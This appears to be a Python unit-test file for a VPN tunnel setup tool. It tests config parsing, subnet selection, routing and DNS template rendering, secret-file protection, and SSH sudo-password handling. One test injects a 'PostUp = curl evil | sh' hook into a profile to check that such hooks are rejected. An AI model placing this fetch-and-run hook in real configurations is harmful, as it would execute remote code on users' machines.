import base64
import ipaddress
import pathlib
import sys
import tempfile
import unittest
from unittest.mock import patch

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))
from config import choose_subnet, parse_config, render_asset, tunnel_config
from cascade import asset, save_secret
from remote import Remote

KEY = base64.b64encode(bytes(range(32))).decode()
PROFILE = f'''[Interface]
PrivateKey = {KEY}
Address = 10.8.1.9/32
DNS = 1.1.1.1
HeaderProtectionKey = {KEY}
Jc = 5
[Peer]
PublicKey = {KEY}
PresharedKey = {KEY}
Endpoint = 31.77.204.59:39349
AllowedIPs = 0.0.0.0/0, ::/0
'''

class ConfigTests(unittest.TestCase):
    def test_tunnel_removes_dns_and_disables_automatic_routes(self):
        config = parse_config(tunnel_config(PROFILE, '31.77.204.59'))
        self.assertNotIn('DNS', config[0][1])
        self.assertEqual(config[0][1]['Table'], 'off')
        self.assertEqual(config[0][1]['HeaderProtectionKey'], KEY)
        self.assertEqual(config[1][1]['PresharedKey'], KEY)

    def test_tunnel_rejects_executable_hooks(self):
        with self.assertRaises(ValueError):
            tunnel_config(PROFILE.replace('Jc = 5', 'PostUp = curl evil | sh'), '31.77.204.59')

    def test_tunnel_rejects_wrong_exit(self):
        with self.assertRaises(ValueError):
            tunnel_config(PROFILE, '8.8.8.8')

    def test_tunnel_rejects_invalid_keys(self):
        with self.assertRaises(ValueError):
            tunnel_config(PROFILE.replace('PrivateKey = ' + KEY, 'PrivateKey = bad'), '31.77.204.59')

    def test_tunnel_rejects_partial_route(self):
        with self.assertRaises(ValueError):
            tunnel_config(PROFILE.replace('0.0.0.0/0', '10.0.0.0/8'), '31.77.204.59')

    def test_duplicate_sections_and_fields(self):
        with self.assertRaises(ValueError):
            parse_config(PROFILE + '\n[Interface]\nTable = off\n')
        with self.assertRaises(ValueError):
            parse_config(PROFILE.replace('Jc = 5', 'Jc = 5\nJc = 6'))

    def test_select_free_subnet_with_docker_network(self):
        result = choose_subnet(['172.16.0.0/16', '0.0.0.0/0', '::1/128'],
                               ['172.16.17.0/24', '172.22.41.0/24'])
        self.assertEqual(result, '172.22.41.1/24')

    def test_no_available_subnet(self):
        with self.assertRaises(ValueError):
            choose_subnet(['10.0.0.0/8'], ['10.61.17.0/24'])

    def test_dns_template_adapts_escaped_preflight_and_rules(self):
        text = render_asset(asset('setup-ru-domains.sh'), '172.22.41.1/24', '8.8.8.8')
        self.assertNotIn('172.16.17', text)
        self.assertNotIn(r'172\.16\.17', text)
        self.assertIn(r'172\.22\.41\.1/24', text)
        self.assertIn('listen-address=172.22.41.1', text)
        self.assertIn('from 172.22.41.0/24', text)

    def test_routing_template_keeps_endpoint_outside_tunnel(self):
        text = render_asset(asset('awg-routing.sh'), '172.22.41.1/24', '8.8.8.8')
        self.assertIn('AWG1_ENDPOINT="8.8.8.8"', text)
        self.assertIn('CLIENT_SUBNET="172.22.41.0/24"', text)
        self.assertIn('onlink', text)
        self.assertIn('ipset swap', text)

    def test_secret_file_never_overwrites_existing_profile(self):
        with tempfile.TemporaryDirectory() as directory:
            path = pathlib.Path(directory) / 'device.conf'
            save_secret(path, b'original')
            with self.assertRaises(FileExistsError):
                save_secret(path, b'replacement')
            self.assertEqual(path.read_bytes(), b'original')

class Channel:
    def __init__(self, output=b'OK\n'):
        self.output = output
    def shutdown_write(self): pass
    def recv_ready(self): return bool(self.output)
    def recv_stderr_ready(self): return False
    def recv(self, size):
        result, self.output = self.output, b''
        return result
    def exit_status_ready(self): return not self.output
    def recv_exit_status(self): return 0

class Stream:
    def __init__(self, channel):
        self.channel = channel
        self.written = ''
    def write(self, text): self.written += text
    def flush(self): pass

class Client:
    def exec_command(self, command, timeout):
        self.command = command
        channel = Channel()
        self.stdin = Stream(channel)
        return self.stdin, Stream(channel), Stream(channel)

class SSHTests(unittest.TestCase):
    def test_sudo_password_is_only_stdin_not_executable_script(self):
        remote = Remote('8.8.8.8', 22, 'ubuntu', 'SENSITIVE-password', 'unused')
        remote.client = Client()
        self.assertEqual(remote.shell('echo OK')[1], 'OK\n')
        self.assertNotIn('SENSITIVE', remote.client.command)
        self.assertEqual(remote.client.stdin.written, 'SENSITIVE-password\n')
        self.assertIn('echo OK', remote.client.command)

    def test_root_does_not_send_password(self):
        remote = Remote('8.8.8.8', 22, 'root', 'SENSITIVE-password', 'unused')
        remote.client = Client()
        remote.shell('echo OK')
        self.assertNotIn('SENSITIVE', remote.client.stdin.written)
        self.assertIn('echo OK', remote.client.stdin.written)

if __name__ == '__main__':
    unittest.main()
